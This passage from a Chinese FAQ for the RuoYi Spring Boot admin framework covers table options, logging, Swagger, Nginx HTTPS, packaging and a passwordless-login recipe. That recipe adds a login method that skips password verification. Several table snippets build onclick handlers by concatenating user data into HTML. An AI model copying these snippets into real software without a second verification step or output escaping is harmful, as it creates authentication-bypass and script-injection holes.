 this.buildFooter();
 buildFooter : function() {
 	var html ='此处省略一些相关JS代码';
 	$(document.body).append(html);
 },

 3. 删除此函数和及初始方法后覆盖文件
 4. 重启项目后，广告就会消失了

## 如何支持多类型数据库

对于某些特殊需要支持不同数据库，参考以下支持`oracle` `mysql`配置

 <dependency>
 	<groupId>com.oracle</groupId>
 	<artifactId>ojdbc6</artifactId>
 	<version>11.2.0.3</version>
 </dependency>

## 如何实现翻页保留选择

 1. 配置`checkbox`选项`field`属性为`state`

 {
 	field: 'state',
 	checkbox: true
 },

 2. 表格选项`options`添加`rememberSelected`

 rememberSelected: true,

## 如何实现跳转至指定页

 1. 表格选项`options`添加`showPageGo`

 showPageGo: true,

## 如何自定义查询条件参数

1、在`options`中添加`queryParams`参数

 var options = {
 	url: prefix + "/list",
 	queryParams: queryParams,
 	columns: [{
 		field: 'id',
 		title: '主键'
 	},
 	{
 		field: 'name',
 		title: '名称'
 	}]
 };
 $.table.init(options);

2、在当前页添加`queryParams`方法设置自定义查询条件如`userName`

 function queryParams(params) {
 	var search = $.table.queryParams(params);
 	search.userName = $("#userName").val();
 	return search;
 }

请求后台参数为：pageSize、pageNum、searchValue、orderByColumn、isAsc、`userName`

3、如果是表格树，添加参数`ajaxParams`参数

 var options = {
 	code: "deptId",
 	parentCode: "parentId",
 	uniqueId: "deptId",
 	url: prefix + "/list",
 	ajaxParams: {
 		"userId": "1",
 		"userName": "ruoyi"
 	},
 	columns: [{
 		field: 'id',
 		title: '主键'
 	},
 	{
 		field: 'name',
 		title: '名称'
 	}]
 };
 $.treeTable.init(options);

## 如何让表格某些列隐藏掉

1、在`options`中`columns`设置`visible`

 visible: false, // 隐藏某列（列选项可见）
 ignore: true, // 列选项不可见

对于需要列选项不可见状态可以设置`ignore`

## 如何给默认的表格加边框

`table-striped` 换成 `table-bordered`

 <div class="col-sm-12 select-table table-bordered">
 <table id="bootstrap-table"></table>
 </div>

提示

如果是表格树加边框还需要在`options`添加`bordered:true`

## 普通用户创建文件无权限

常见的有几种错误，对应去调整即可。

1、修改`logback.xml`，value路径

 <property name="log.path" value="/home/ruoyi/logs" />

2、修改`ehcache-shiro.xml`，path路径

 <diskStore path="java.io.tmpdir"/>

3、修改`tomcat`临时的日志目录

 server:
 tomcat:
 basedir: /home/ruoyi/temp

## Druid关闭掉ping的方式

在使用了新版的`druid`以后，日志中会一直在报`warn`，内容是`discard long time none received connection. , jdbcUrl : ...`，程序运行并没有受到影响，只是会不定时有警告，解决方案是可以回退到`1.1.22`可以消除警告，也可以通过关闭`mysql`的`usePingMethod`关闭`ping`检查。

**启动类的main方法关闭usePingMethod**

 public class RuoYiApplication
 {
 public static void main(String[] args)
 {
 // System.setProperty("spring.devtools.restart.enabled", "false");
 System.setProperty("druid.mysql.usePingMethod", "false");
 SpringApplication.run(RuoYiApplication.class, args);
 System.out.println("(♥◠‿◠)ﾉﾞ 若依启动成功 ლ(´ڡ`ლ)ﾞ \n" +
 " .-------. ____ __ \n" +
 " | _ _ \\ \\ \\ / / \n" +
 " | ( ' ) | \\ _. / ' \n" +
 " |(_ o _) / _( )_ .' \n" +
 " | (_,_).' __ ___(_ o _)' \n" +
 " | |\\ \\ | || |(_,_)' \n" +
 " | | \\ `' /| `-' / \n" +
 " | | \\ / \\ / \n" +
 " ''-' `'-' `-..-' ");
 }
 }

问题相关issues

[https://github.com/alibaba/druid/issues/3873](https://github.com/alibaba/druid/issues/3873)

## 如何降低mysql驱动版本

1、在`pom.xml`中`properties`新增节点如：

 <mysql.version>6.0.6</mysql.version>

2、单应用可以不添加，多模块需要在`dependencyManagement`声明依赖

 <dependency>
 	<groupId>mysql</groupId>
 	<artifactId>mysql-connector-java</artifactId>
 	<version>${mysql.version}</version>
 </dependency>

注意：如果是6以下的版本需要修改`application-druid.yml`中`driverClassName`
com.mysql.jdbc.Driver 是 mysql-connector-java 5中的
com.mysql.cj.jdbc.Driver 是 mysql-connector-java 6中的

## 如何配置tomcat访问日志

1、修改`application.yml`中的`server`开发环境配置

# 存放Tomcat的日志目录

 basedir: D:/tomcat
 accesslog:

# 开启日志记录

 enabled: true

# 访问日志存放目录

 directory: logs

## 如何配置包路径日志级别

例如`echache`日志级别默认是`info`，我们需要修改`ehcache`的日志级别`warn`

可通过`application.yml`中的`logging.level`控制。设置对应包路径日志级别。

## 如何配置项目访问根路径

目前项目后台访问默认路径是：`http://localhost:80`，如果需要自定义`项目名`或`端口`可以修改配置文件`src/main/resources/application.yml`

 server:
 port: 8080
 servlet:
 context-path: /ruoyi

此配置后访问的默认路径是：`http://localhost:8080/ruoyi`

## Swagger的启用和禁用

可通过`application.yml`中的`swagger.enable`控制。为`true`时表示启用，为`false`时表示禁用。

记得关闭

为了系统安全，通常生产环境不建议开启swagger。

## 如何汉化系统接口Swagger

想必很多小伙伴都曾经使用过`Swagger`，但是打开UI界面是纯英文的界面并不太友好，作为国人还是习惯中文界面。

 1. 找到m2/repository/io/springfox/springfox-swagger-ui/x.x.x/springfox-swagger-ui-x.x.x.jar
 2. 修改对应springfox-swagger-ui-x.x.x.jar包内`resources`目录下`swagger-ui.html`，添加如下JS代码

 <script src='webjars/springfox-swagger-ui/lang/translator.js' type='text/javascript'></script>
 <script src='webjars/springfox-swagger-ui/lang/zh-cn.js' type='text/javascript'></script>

 2. 本地修改结束后，在覆盖压缩包文件重启就实现汉化了

## Swagger接口出现转换错误

 {
 "msg": "Failed to convert property value of type 'java.lang.String' to required type 'java.util.Map' for property 'params'; nested exception is java.lang.IllegalStateException: Cannot convert value of type 'java.lang.String' to required type 'java.util.Map' for property 'params': no matching editors or conversion strategy found",
 "code": 500
 }

一般在`Swagger`页面执行查询接口时出现。`params`是`BaseEntity.java`的属性，请求的时候把默认的值`{}`置空就行了。

如果不想看到他，`BaseEntity.java`中的`params`参数加上`@ApiModelProperty(hidden = true)`

 /** 请求参数 */
 @ApiModelProperty(hidden = true)
 private Map<String, Object> params;

## 如何在html页面格式化日期

Thymeleaf主要使用`org.thymeleaf.expression.Dates`这个类来处理日期，在模板中使用"#dates"来表示这个对象。

1、格式化日期
`[[${#dates.format(date)}]]` 或 `th:text="${#dates.format(date)}`
`[[${#dates.formatISO(date)}]]` 或 `th:text="${#dates.formatISO(date)}`
`[[${#dates.format(date, 'yyyy-MM-dd HH:mm:ss')}]]` 或 `th:text="${#dates.format(date, 'yyyy-MM-dd HH:mm:ss')}`

2、获取日期字段
获取当前的年份：`[[${#dates.year(date)}]]`
获取当前的月份：`[[${#dates.month(date)}]]`
获取当月的天数：`[[${#dates.day(date)}]]`
获取当前的小时：`[[${#dates.hour(date)}]]`
获取当前的分钟：`[[${#dates.minute(date)}]]`
获取当前的秒数：`[[${#dates.second(date)}]]`
获取当前的毫秒：`[[${#dates.millisecond(date)}]]`
获取当前的月份名称：`[[${#dates.monthName(date)}]]`
获取当前是星期几：`[[${#dates.dayOfWeek(date)-1}]]`

## 如何在表格中实现图片预览

对于某些图片需要在表格中显示，可以使用`imageView`方法

 // 在columns中格式化对应相关的列属性
 {
 	field: 'avatar',
 	title: '用户头像',
 	formatter: function(value, row, index) {
 		return $.table.imageView(value, '/profile/avatar');
 	}
 },

多图片预览可以自己实现，示例。

 // 传入value 图片地址数组
 previewImg: function(value) {
 var data = [];
 for (var key of value) {
 var json = {};
 json.src = key;
 data.push(json);
 }
 layer.photos({
 photos: {
 "data": data
 },
 anim: 6 // 0-6的选择，指定弹出图片动画类型，默认随机
 });
 },

## 如何去掉页脚及左侧菜单栏

1、去除页脚`修改style.css`，同时删除`index.html`元素

 #content-main {
 height: calc(100% - 91px);
 overflow: hidden;
 }

 <div class="footer">
 <div class="pull-right">© [[${copyrightYear}]] RuoYi Copyright </div>
 </div>

2、去左侧菜单栏（收起时隐藏左侧菜单）`修改style.css`

 body.fixed-sidebar.mini-navbar #page-wrapper {
 margin: 0 0 0 0px;
 }

 body.body-small.fixed-sidebar.mini-navbar #page-wrapper {
 margin: 0 0 0 0px;
 }

3、去左侧菜单栏（收起时隐藏左侧菜单）`修改index.js`

 function() {
 if ($(this).width() < 769) {
 $('body').addClass('mini-navbar');
 $('.navbar-static-side').fadeIn(); // 换成 $('.navbar-static-side').hide();
 $(".sidebar-collapse .logo").addClass("hide");
 }
 });

 function SmoothlyMenu() {
 if (!$('body').hasClass('mini-navbar')) {
 	$(".navbar-static-side").show(); // 添加显示这一行
 $('#side-menu').hide();
 $(".sidebar-collapse .logo").removeClass("hide");
 setTimeout(function() {
 $('#side-menu').fadeIn(500);
 },
 100);
 } else if ($('body').hasClass('fixed-sidebar')) {
 	$(".navbar-static-side").hide(); // 添加隐藏这一行
 $('#side-menu').hide();
 $(".sidebar-collapse .logo").addClass("hide");
 setTimeout(function() {
 $('#side-menu').fadeIn(500);
 },
 300);
 } else {
 $('#side-menu').removeAttr('style');
 }
 }

4、隐藏左侧菜单，需要添加`.canvas-menu`到body元素

 <body class = "canvas-menu">

## 登录页如何开启注册用户功能

在菜单`参数设置`修改参数键名`sys.account.registerUser`设置`true`即可。默认为`false`关闭。

## 如何限制账户只能一个人登录

在`application.yml`设置`maxSession`为`1`即可。

## 登录页面如何不显示验证码

在`application.yml`设置`captchaEnabled`为`false`即可

## 如何Excel导出子对象多个字段

 // 单个字段导出
 @Excel(name = "部门名称", targetAttr = "deptName", type = Type.EXPORT)
 private Dept dept;

 // 多个字段导出
 @Excels({
 @Excel(name = "部门名称", targetAttr = "deptName", type = Type.EXPORT),
 @Excel(name = "部门负责人", targetAttr = "leader", type = Type.EXPORT)
 })
 private Dept dept;

## 更多操作字符串参数读取问题

事件中需要传递字符串参数，可以参考`resetPwd`传递方式。

 onclick=resetPwd(" + row.userId + ',' + "'" + row.userName + "'" + ")

完整代码

 formatter: function(value, row, index) {
 	var actions = [];
 	actions.push('<a class="btn btn-success btn-xs ' + editFlag + '" href="javascript:void(0)" onclick="$.operate.editTab(\'' + row.userId + '\')"><i class="fa fa-edit"></i>编辑</a> ');
 	actions.push('<a class="btn btn-danger btn-xs ' + removeFlag + '" href="javascript:void(0)" onclick="$.operate.remove(\'' + row.userId + '\')"><i class="fa fa-remove"></i>删除</a> ');
 	var more = [];
 	more.push("<a class='btn btn-default btn-xs " + resetPwdFlag + "' href='javascript:void(0)' onclick=resetPwd(" + row.userId + ',' + "'" + row.userName + "'" + ")><i class='fa fa-key'></i>重置密码</a> ");
 	more.push("<a class='btn btn-default btn-xs " + editFlag + "' href='javascript:void(0)' onclick='authRole(" + row.userId + ")'><i class='fa fa-check-square-o'></i>分配角色</a>");
 	actions.push('<a tabindex="0" class="btn btn-info btn-xs" role="button" data-container="body" data-placement="left" data-toggle="popover" data-html="true" data-trigger="hover" data-content="' + more.join('') + '"><i class="fa fa-chevron-circle-right"></i>更多操作</a>');
 	return actions.join('');
 }

## 单元格内容过长显示处理方法

1、使用系统自带的方法格式化处理

 {
 	field: 'remark',
 	title: '备注',
 	align: 'center',
 	formatter: function(value, row, index) {
 		return $.table.tooltip(value);
 	}
 },

2、添加css控制

 .select-table table {
 table-layout:fixed;
 }

 .select-table .table td {
 	/* 超出部分隐藏 */
 	overflow:hidden;
 	/* 超出部分显示省略号 */
 text-overflow:ellipsis;
 /*规定段落中的文本不进行换行 */
 white-space:nowrap;
 /* 配合宽度来使用 */
 	height:40px;
 }

## 表格禁用某列复选框选择方法

条件成立禁用checkbox返回（disabled : true）即可。

 {
 	checkbox: true,
 	formatter: function (value, row, index) {
 		if($.common.equals("ry", row.loginName)){
 			return { disabled : true}
 		} else {
 			return { disabled : false}
 		}
 	}
 },

## 表格默认勾选某列复选框方法

条件成立禁用checkbox返回（disabled : true）即可。

 {
 	checkbox: true,
 	formatter: function (value, row, index) {
 		if($.common.equals("ry", row.loginName)){
 			return { checked : true}
 		} else {
 			return { checked : false}
 		}
 	}
 },

提示

如果默认勾选，并且配置了 `rememberSelected: true,` 需要特殊处理下。参考demo

 <!DOCTYPE html>
 <html lang="zh" xmlns:th="http://www.thymeleaf.org" xmlns:shiro="http://www.pollix.at/thymeleaf/shiro">
 <head>
 	<th:block th:include="include :: header('翻页记住选择')" />
 </head>
 <body class="gray-bg">
 <div class="container-div">
 	<div class="btn-group-sm" id="toolbar" role="group">
 	 <a class="btn btn-success" onclick="checkItem()">
 	 <i class="fa fa-check"></i> 选中项
 	 </a>
 </div>
 		<div class="row">
 			<div class="col-sm-12 select-table table-striped">
 				<table id="bootstrap-table"></table>
 			</div>
 		</div>
 	</div>
 <div th:include="include :: footer"></div>
 <script th:inline="javascript">
 var prefix = ctx + "demo/table";
 var datas = [[${@dict.getType('sys_normal_disable')}]];

 $(function() {
 var options = {
 uniqueId: "userCode",
 url: prefix + "/list",
 		 rememberSelected: true,
 columns: [{
 	field: 'state',
 		 checkbox: true,
 		 formatter: function(value, row, index) {
 		 	if($.inArray(row.userCode, table.rememberSelectedIds[table.options.id]) !== -1 || row.userCode == 1000001 || row.userCode == 1000002){
 		 		if($.inArray(row.userCode, uncheckUserCode) !== -1)
 		 		{
 		 			return { checked : false };
 		 		}
 		 		var selectedRows = table.rememberSelecteds[table.options.id];
 		 		func = $.inArray('check', ['check', 'check-all']) > -1 ? 'union' : 'difference';
 		 		if($.common.isNotEmpty(selectedRows)) {
 		 			table.rememberSelecteds[table.options.id] = _[func](selectedRows, row);
 	 			} else {
 	 				table.rememberSelecteds[table.options.id] = _[func]([], row);
 	 			}
 		 		return { checked : true };
 		 	}
 		 	return { checked : false };
 		 	}
 		 },
 				{
 					field : 'userId',
 					title : '用户ID'
 				},
 				{
 					field : 'userCode',
 					title : '用户编号'
 				},
 				{
 					field : 'userName',
 					title : '用户姓名'
 				},
 				{
 					field : 'userPhone',
 					title : '用户手机'
 				},
 				{
 					field : 'userEmail',
 					title : '用户邮箱'
 				},
 				{
 				 field : 'userBalance',
 				 title : '用户余额'
 				},
 				{
 field: 'status',
 title: '用户状态',
 align: 'center',
 formatter: function(value, row, index) {
 	return $.table.selectDictLabel(datas, value);
 }
 },
 		 {
 		 title: '操作',
 		 align: 'center',
 		 formatter: function(value, row, index) {
 		 	var actions = [];
 		 	actions.push('<a class="btn btn-success btn-xs" href="#"><i class="fa fa-edit"></i>编辑</a> ');
 actions.push('<a class="btn btn-danger btn-xs" href="#"><i class="fa fa-remove"></i>删除</a>');
 						return actions.join('');
 		 }
 		 }]
 };
 $.table.init(options);
 });

 var uncheckUserCode = [];
 	$("#bootstrap-table").on("uncheck.bs.table uncheck-all.bs.table", function (e, rows) {
 		if(rows.length > 0) {
 			for (var index in rows) {
 				uncheckUserCode.unshift(rows[index].userCode);
 		 }
 		} else {
 			uncheckUserCode.unshift(rows.userCode);
 		}
 	});

 	$("#bootstrap-table").on("check.bs.table check-all.bs.table", function (e, rows) {
 		if(rows.length > 0) {
 			for (var index in rows) {
 				deleteItem(rows[index].userCode);
 		 }
 		} else {
 			deleteItem(rows.userCode);
 		}
 	});

 	function deleteItem(item) {
 	 for (var key in uncheckUserCode) {
 	 if (uncheckUserCode[key] === item) {
 	 	uncheckUserCode.splice(key, 1)
 	 }
 	 }
 	}

 // 选中数据
 function checkItem(){
 	// var arrays = $.table.selectColumns("userId");
 	var arrays = $.table.selectColumns("userCode");
 	alert(arrays);
 }
 </script>
 </body>
 </html>

## 页面如何一次初始化多个表格

在`options`中添加`id`参数，如果有按钮组也需要添加`toolbar`。

 // 表格1
 var options = {
 	id: "bootstrap-table1",
 toolbar: "toolbar1",
 	// 省略 ....
 };
 $.table.init(options);

 // 表格2
 var options = {
 	id: "bootstrap-table2",
 toolbar: "toolbar2",
 	// 省略 ....
 };
 $.table.init(options);

## 表格底部合计列拖动显示问题

在`options`中添加`onLoadSuccess`参数。

 onLoadSuccess: onLoadSuccess,

 // 监听表体fixed-table-body滚动事件，赋值给表尾fixed-table-footer
 function onLoadSuccess() {
 	$(".fixed-table-body").on("scroll",function(){
 		var sl=this.scrollLeft;
 		$(this).next()[0].scrollLeft = sl;
 	})
 }

## 表格操作列传递行数据的对象

传递JSON字符串

 actions.push('<a class="btn btn-success btn-xs href="javascript:void(0)" onclick="edit(' + JSON.stringify(row).replace(/"/g, '&quot;') + ')"><i class="fa fa-edit"></i>编辑</a> ');

传递JSON对象

 actions.push("<a class='btn btn-success btn-xs href='javascript:void(0)' onclick='edit(" + JSON.stringify(row) + ")'><i class='fa fa-edit'></i>编辑</a> ");

获取xxxx字段

 function edit(row) {
 alert(row.xxxx);
 }

## 日期控件初始化时间并格式化

使用thymeleaf在页面直接获取当前时间并格式化输出

 <input type="text" th:value="${#dates.format(new java.util.Date(), 'yyyy-MM-dd')}" />
 <a th:text="${#dates.format(new java.util.Date().getTime(), 'yyyy-MM-dd HH:mm:ss')}">time</a>

## 如何调整首页左侧菜单栏宽度

调整`style.css`对应样式宽度，例如宽度200修改成250

 body.fixed-sidebar .navbar-static-side, body.canvas-menu .navbar-static-side {
 width: 250px;
 }

 nav .logo {
 	width: 250px;
 }

 #page-wrapper {
 margin: 0 0 0 250px;
 }

## 如何默认显示表格卡片视图

在`options`中添加 `mobileResponsive` `cardView` 参数

 mobileResponsive: false,
 cardView: true,

## 编辑和删除操作按钮不可用

这种情况一般是因为第一列不是唯一键或`formatter`序号造成的。解决方案如下，指定唯一列属性 配合删除/修改使用 未指定则使用表格行首列

在`options`中添加 `uniqueId`参数，`userId`修改成你表的唯一列字段。

 uniqueId: 'userId',

## Tomcat部署多个War包项目异常

`default-domain`的值不一样就可以了 在`application.yml`里面配置上

 spring:
 jmx:
 default-domain: applicationname

## 部署多个项目Ehcache缓存异常

同一服务器部署多个项目，有可能会导致`shiro-activeSessionCache`缓存冲突。

 net.sf.ehcache.ObjectExistsException: Cache shiro-activeSessionCache already exists

可以在`ShiroConfig`设置不同名称区分一下就可以了。

 public OnlineSessionDAO sessionDAO()
 {
 OnlineSessionDAO sessionDAO = new OnlineSessionDAO();
 sessionDAO.setActiveSessionsCacheName("缓存名字");
 return sessionDAO;
 }

## Tomcat临时目录tmp抛错误异常

首先，我们应该知道，对于http POST请求来说，它需要使用这个临时目录来存储post数据。
其次，因为该目录是挂在到/temp目录下的临时文件，那么对于一些OS系统，像centOS将经常删除这个临时目录，所有导致该目录不存在了

**解决方案**

1.在`application.yml`文件中设置`multipart` `location` ，并重启项目

 spring:
 http:
 multipart:
 location: /data/upload_tmp

2.在`application.yml`文件中设置

 server
 tomcat:
 basedir: /tmp/tomcat

3.在配置文件添加`bean`

 @Bean
 public MultipartConfigElement multipartConfigElement() {
 　　MultipartConfigFactory factory = new MultipartConfigFactory();
 　　factory.setLocation("/tmp/tomcat");
 　　return factory.createMultipartConfig();
 }

4.添加启动参数`-java.tmp.dir=/path/to/application/temp/`，并重启。

## 如何部署配置支持https访问

`Nginx` 配置为例，完整流程如下

**申请下载ssl证书** 证书有很多种，申请成功后会得到一个压缩包，里面有2个证书

1、安装`OpenSSL` `yum -y install openssl openssl-devel`

2、运行添加`ssl`模块
`./configure --prefix=/usr/local/nginx --with-http_ssl_module`

3、配置完成后，运行命令 `make`

4、然后将刚刚编译好的`nginx`覆盖掉原有的`nginx`（这个时候nginx要停止状态）
`cp objs/nginx /usr/local/nginx/sbin/`

5、复制`crt`证书文件和`key`私钥文件到`Nginx`服务器`/usr/local/nginx/conf`目录（此处为 `Nginx` 默认安装目录，请根据实际情况操作）下。

6、编辑 `Nginx` 根目录下的 `conf/nginx.conf` 文件。添加内容如下：

# https 服务配置

 server {

# 侦听80端口

 	listen 443 default ssl;
 	ssl on;
 	#证书文件名称
 	ssl_certificate 1_ruoyi.vip_bundle.crt;
 	#私钥文件名称
 	ssl_certificate_key 2_ruoyi.vip.key;

# 定义访问域名

 	server_name ruoyi.vip;
 	location / {

# 存放了静态页面的根目录

 		root /home/ruoyi/projects/static-web;

# 默认主页

 		index index.html;
 	}
 }

7、重启`Nginx`通过`https`访问 `https://ruoyi.vip`

8、如需把`http`的域名请求转成`https`，添加`rewrite`

 rewrite ^(.*) https://$server_name$1 permanent;

9、解决重定向后https变成了http 的问题

 proxy_redirect http:// https://;

## 特殊字符串被过滤的解决办法

默认所有的都会过滤脚本，可以在`application.yml`配置`xss.excludes`属性排除`URL`

## 进入首页如何自动展开某菜单

例如，进入自动打开用户管理，调用`applyPath`，填入你请求菜单对应的url地址。

 applyPath("/system/role")

## 进入首页如何默认记忆控制台

例如用户退出后，下次登陆系统，能默认打开之前工作路径。

可以在`index.html`，`index-topnav.html`，去掉`window.performance.navigation.type == 1`

 if($.common.equals("history", mode) && window.performance.navigation.type == 1)

换成

 if($.common.equals("history", mode))

## 打包如何分离jar包和资源文件

特殊情况需要分离`lib`和`resouce`可以修改`ruoyi-admin` 参考如下

 <?xml version="1.0" encoding="UTF-8"?>
 <project xmlns="http://maven.apache.org/POM/4.0.0"
 xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
 xsi:schemaLocation="http://maven.apache.org/POM/4.0.0 http://maven.apache.org/xsd/maven-4.0.0.xsd">
 <parent>
 <artifactId>ruoyi</artifactId>
 <groupId>com.ruoyi</groupId>
 <version>4.4.0</version>
 </parent>
 <modelVersion>4.0.0</modelVersion>
 	<packaging>jar</packaging>
 <artifactId>ruoyi-admin</artifactId>

 	<description>
 	 web服务入口
 	</description>

 <dependencies>

 <dependency>
 <groupId>org.springframework.boot</groupId>
 <artifactId>spring-boot-starter-thymeleaf</artifactId>
 </dependency>

 		<dependency>
 			<groupId>org.springframework.boot</groupId>
 			<artifactId>spring-boot-devtools</artifactId>
 			<optional>true</optional>
 		</dependency>

 		<dependency>
 			<groupId>io.springfox</groupId>
 			<artifactId>springfox-swagger2</artifactId>
 		</dependency>

 <dependency>
 <groupId>io.swagger</groupId>
 <artifactId>swagger-annotations</artifactId>
 <version>1.5.21</version>
 </dependency>

 <dependency>
 <groupId>io.swagger</groupId>
 <artifactId>swagger-models</artifactId>
 <version>1.5.21</version>
 </dependency>

 		<dependency>
 			<groupId>io.springfox</groupId>
 			<artifactId>springfox-swagger-ui</artifactId>
 		</dependency>

 <dependency>
 <groupId>mysql</groupId>
 <artifactId>mysql-connector-java</artifactId>
 </dependency>

 <dependency>
 <groupId>com.ruoyi</groupId>
 <artifactId>ruoyi-framework</artifactId>
 </dependency>

 <dependency>
 <groupId>com.ruoyi</groupId>
 <artifactId>ruoyi-quartz</artifactId>
 </dependency>

 <dependency>
 <groupId>com.ruoyi</groupId>
 <artifactId>ruoyi-generator</artifactId>
 </dependency>

 </dependencies>

 <build>

 <finalName>${project.artifactId}</finalName>
 <plugins>

 <plugin>
 <groupId>org.apache.maven.plugins</groupId>
 <artifactId>maven-dependency-plugin</artifactId>
 <executions>
 <execution>
 <id>copy-dependencies</id>
 <phase>package</phase>
 <goals>
 <goal>copy-dependencies</goal>
 </goals>
 <configuration>

 <outputDirectory>${project.build.directory}/lib</outputDirectory>
 <excludeTransitive>false</excludeTransitive>
 <stripVersion>false</stripVersion>
 <includeScope>runtime</includeScope>
 </configuration>
 </execution>
 </executions>
 </plugin>

 <plugin>
 <artifactId>maven-resources-plugin</artifactId>
 <executions>
 <execution>
 <id>copy-resources</id>
 <phase>package</phase>
 <goals>
 <goal>copy-resources</goal>
 </goals>
 <configuration>
 <resources>
 <resource>
 <directory>src/main/resources</directory>
 </resource>
 </resources>
 <outputDirectory>${project.build.directory}/resources</outputDirectory>
 </configuration>
 </execution>
 </executions>
 </plugin>

 <plugin>
 <groupId>org.apache.maven.plugins</groupId>
 <artifactId>maven-jar-plugin</artifactId>
 <configuration>
 <excludes>
 <exclude>**/*.yml</exclude>
 <exclude>**/*.xml</exclude>
 </excludes>
 </configuration>
 </plugin>

 <plugin>
 <groupId>org.springframework.boot</groupId>
 <artifactId>spring-boot-maven-plugin</artifactId>
 <configuration>
 <layout>ZIP</layout>
 <includes>
 <include>
 <groupId>non-exists</groupId>
 <artifactId>non-exists</artifactId>
 </include>
 </includes>
 </configuration>
 <executions>
 <execution>
 <goals>
 <goal>repackage</goal>
 </goals>
 </execution>
 </executions>
 </plugin>
 </plugins>
 </build>

 </project>

提示

启动命令java -jar -Dloader.path=resources,lib ruoyi-admin.jar

## Linux系统验证码乱码解决方法

在云服务器（少许），或者干净的服务器上，服务器没有安装字体。

1、上传本地的 [Arial.ttf](http://ruoyi.vip/font/Arial.ttf) 字体

2、此时执行以下三个命令：（建立字体索引信息，更新字体缓存）
`mkfontscale` `mkfontdir` `fc-cache -fv`

3、重新刷新你的页面

## 公共数据库定时任务没有被执行

经常会有小伙伴遇到定时任务没有被执行，或者执行了但是报错找不到对应的方法。

定时任务是`分布式`的，如果多个机器链接同一个数据库，定时任务会随机在某个机器上跑，所以有时候不是没有被执行，而是被其他机器上执行了。如果你的方法只在本机有，所以会提示找不到对应定时任务的方法。

这种情况或只有一台机器的话可以注释掉`ScheduleConfig.java`，这样的话就只会走本机（`quartz`相关定时任务的表也不需要），它也不会在去读`quartz`表走集群操作。

## 如何设置用户登录会话超时时间

找到`ruoyi-admin\src\main\resources`下面的`application.yml`配置文件

## 如何实现用户免密登录配置方法

免密使用的场景，例如短信验证码，第三方应用登录等。下面列出一个简单的实现方法，当然还有更多实现方式可以自己尝试。

1、新增一个登录类型枚举类`LoginType`

 package com.ruoyi.framework.shiro.token;

 /**
 * 登录类型枚举类
 *
 * @author ruoyi
 */
 public enum LoginType
 {
 /**
 * 密码登录
 */
 PASSWORD("password"),
 /**
 * 免密码登录
 */
 NOPASSWD("nopasswd");

 private String desc;

 LoginType(String desc)
 {
 this.desc = desc;
 }

 public String getDesc()
 {
 return desc;
 }
 }

2、自定义登录`Token`

 package com.ruoyi.framework.shiro.token;

 import org.apache.shiro.authc.UsernamePasswordToken;

 /**
 * 自定义登录Token
 *
 * @author ruoyi
 */
 public class UserToken extends UsernamePasswordToken
 {
 private static final long serialVersionUID = 1L;

 private LoginType type;

 public UserToken()
 {
 }

 public UserToken(String username, String password, LoginType type, boolean rememberMe)
 {
 super(username, password, rememberMe);
 this.type = type;
 }

 public UserToken(String username, LoginType type)
 {
 super(username, "", false, null);
 this.type = type;
 }

 public UserToken(String username, String password, LoginType type)
 {
 super(username, password, false, null);
 this.type = type;
 }

 public LoginType getType()
 {
 return type;
 }

 public void setType(LoginType type)
 {
 this.type = type;
 }
 }

3、对应`Realm`中添加登录类型判断，例如`UserRealm`（这里演示公用一个`realm`，如单独有免密`realm`不需要）

 /**
 * 登录认证
 */
 @Override
 protected AuthenticationInfo doGetAuthenticationInfo(AuthenticationToken token) throws AuthenticationException
 {
 	UserToken upToken = (UserToken) token;
 	LoginType type = upToken.getType();
 	String username = upToken.getUsername();
 	String password = "";
 	if (upToken.getPassword() != null)
 	{
 		password = new String(upToken.getPassword());
 	}

 	User user = null;
 	try
 	{
 		if (LoginType.PASSWORD.equals(type))
 		{
 			user = loginService.login(username, password);
 		}
 		else if (LoginType.NOPASSWD.equals(type))
 		{
 			user = loginService.login(username);
 		}
 	}
 	catch (CaptchaException e)
 	{
 		throw new AuthenticationException(e.getMessage(), e);
 	}
 	catch (UserNotExistsException e)
 	{
 		throw new UnknownAccountException(e.getMessage(), e);
 	}
 	catch (UserPasswordNotMatchException e)
 	{
 		throw new IncorrectCredentialsException(e.getMessage(), e);
 	}
 	catch (UserPasswordRetryLimitExceedException e)
 	{
 		throw new ExcessiveAttemptsException(e.getMessage(), e);
 	}
 	catch (UserBlockedException e)
 	{
 		throw new LockedAccountException(e.getMessage(), e);
 	}
 	catch (RoleBlockedException e)
 	{
 		throw new LockedAccountException(e.getMessage(), e);
 	}
 	catch (Exception e)
 	{
 		log.info("对用户[" + username + "]进行登录验证..验证未通过{}", e.getMessage());
 		throw new AuthenticationException(e.getMessage(), e);
 	}
 	SimpleAuthenticationInfo info = new SimpleAuthenticationInfo(user, password, getName());
 	return info;
 }

4、`LoginService`添加`login`方法，去掉密码验证。

 /**
 * 登录
 */
 public User login(String username)
 {
 	// 验证码校验
 	if (!StringUtils.isEmpty(ServletUtils.getRequest().getAttribute(ShiroConstants.CURRENT_CAPTCHA)))
 	{
 		AsyncManager.me().execute(AsyncFactory.recordLogininfor(username, Constants.LOGIN_FAIL, MessageUtils.message("user.jcaptcha.error")));
 		throw new CaptchaException();
 	}
 	// 用户名或密码为空 错误
 	if (StringUtils.isEmpty(username))
 	{
 		AsyncManager.me().execute(AsyncFactory.recordLogininfor(username, Constants.LOGIN_FAIL, MessageUtils.message("not.null")));
 		throw new UserNotExistsException();
 	}

 	// 用户名不在指定范围内 错误
 	if (username.length() < UserConstants.USERNAME_MIN_LENGTH
 			|| username.length() > UserConstants.USERNAME_MAX_LENGTH)
 	{
 		AsyncManager.me().execute(AsyncFactory.recordLogininfor(username, Constants.LOGIN_FAIL, MessageUtils.message("user.password.not.match")));
 		throw new UserPasswordNotMatchException();
 	}

 	// 查询用户信息
 	User user = userService.selectUserByLoginName(username);

 	if (user == null)
 	{
 		AsyncManager.me().execute(AsyncFactory.recordLogininfor(username, Constants.LOGIN_FAIL, MessageUtils.message("user.not.exists")));
 		throw new UserNotExistsException();
 	}

 	if (UserStatus.DELETED.getCode().equals(user.getDelFlag()))
 	{
 		AsyncManager.me().execute(AsyncFactory.recordLogininfor(username, Constants.LOGIN_FAIL, MessageUtils.message("user.password.delete")));
 		throw new UserDeleteException();
 	}

 	if (UserStatus.DISABLE.getCode().equals(user.getStatus()))
 	{
 		AsyncManager.me().execute(AsyncFactory.recordLogininfor(username, Constants.LOGIN_FAIL, MessageUtils.message("user.blocked", user.getRemark())));
 		throw new UserBlockedException();
 	}

 	AsyncManager.me().execute(AsyncFactory.recordLogininfor(username, Constants.LOGIN_SUCCESS, MessageUtils.message("user.login.success")));
 	recordLoginInfo(user);
 	return user;
 }

